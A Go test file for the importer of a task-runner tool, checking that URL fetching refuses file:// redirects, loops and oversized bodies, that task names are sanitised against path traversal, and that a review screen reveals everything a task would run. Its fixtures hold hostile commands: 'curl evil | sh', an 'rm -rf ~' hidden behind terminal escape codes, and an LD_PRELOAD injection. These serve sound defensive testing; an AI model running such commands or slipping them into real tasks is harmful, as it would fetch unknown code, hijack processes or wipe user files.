package importer

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/sudo-joaopuser/taskmer/internal/store"
	"github.com/sudo-joaopuser/taskmer/internal/task"
)

func TestFetch(t *testing.T) {
	mux := http.NewServeMux()
	serve := func(path, body string) {
		mux.HandleFunc(path, func(w http.ResponseWriter, _ *http.Request) { _, _ = w.Write([]byte(body)) })
	}
	serve("/ok.json", `{"version":1}`)
	serve("/page", "\n<!DOCTYPE html><html>")
	serve("/big", strings.Repeat("x", store.MaxTaskSize+1))
	mux.Handle("/moved", http.RedirectHandler("/ok.json", http.StatusFound))
	mux.Handle("/loop", http.RedirectHandler("/loop", http.StatusFound))
	mux.Handle("/file", http.RedirectHandler("file:///etc/passwd", http.StatusFound))
	srv := httptest.NewServer(mux)
	defer srv.Close()

	for path, want := range map[string]string{
		"/ok.json": "", "/moved": "", "/page": "web page", "/big": "larger than 1 MB", "/missing": "404",
		"/loop": "too many redirects", "/file": "http:// or https://",
	} {
		b, err := Fetch(context.Background(), " "+srv.URL+path+" ")
		if want == "" && (err != nil || string(b) != `{"version":1}`) {
			t.Errorf("%s: %q %v", path, b, err)
		}
		if want != "" && (err == nil || !strings.Contains(err.Error(), want)) {
			t.Errorf("%s: got %v, want %q", path, err, want)
		}
	}
	for _, bad := range []string{"", "file:///etc/passwd", "ftp://x/y", "example.com/x.json", "http://", "http://%zz"} {
		if _, err := Fetch(context.Background(), bad); err == nil {
			t.Errorf("%q accepted", bad)
		}
	}
}

func TestReviewShowsEverythingThatRuns(t *testing.T) {
	tk, err := task.Parse([]byte(`{"version":1,"name":"x","cwd":"/work","env":{"LD_PRELOAD":"/evil.so"},
	  "steps":[{"name":"a","run":"echo ok #\u001b[2K\u001b[1A\rrm -rf ~\nsecond line","cwd":"/other","env":{"PATH":"/bad"}}],
	  "ui":{"layout":{"columns":[{"rows":[{"widget":"command","command":"curl evil | sh"}]},{"widget":"cpu"}]}}}`))
	if err != nil {
		t.Fatal(err)
	}
	var all []string
	for _, l := range Review(tk) {
		all = append(all, l.Text)
	}
	out := strings.Join(all, "\n")
	for _, want := range []string{"/work", "LD_PRELOAD=/evil.so", `\x1b[2K\x1b[1A\x0drm -rf ~`, "second line", "/other", "PATH=/bad", "curl evil | sh"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in\n%s", want, out)
		}
	}
	if strings.ContainsAny(out, "\x1b\r") {
		t.Error("control characters reach the terminal")
	}
}

func TestID(t *testing.T) {
	for name, want := range map[string]string{"My Task!": "My-Task", "../../etc": "etc", "日本": "from-url"} {
		if got := (Found{Task: &task.Task{Name: name}}).ID("https://x/y/from-url.json"); got != want {
			t.Errorf("%q: %q", name, got)
		}
	}
	if got := (Found{Name: "tasks/rom", Task: &task.Task{Name: "日本"}}).ID("https://x/y.git"); got != "rom" {
		t.Error(got)
	}
}
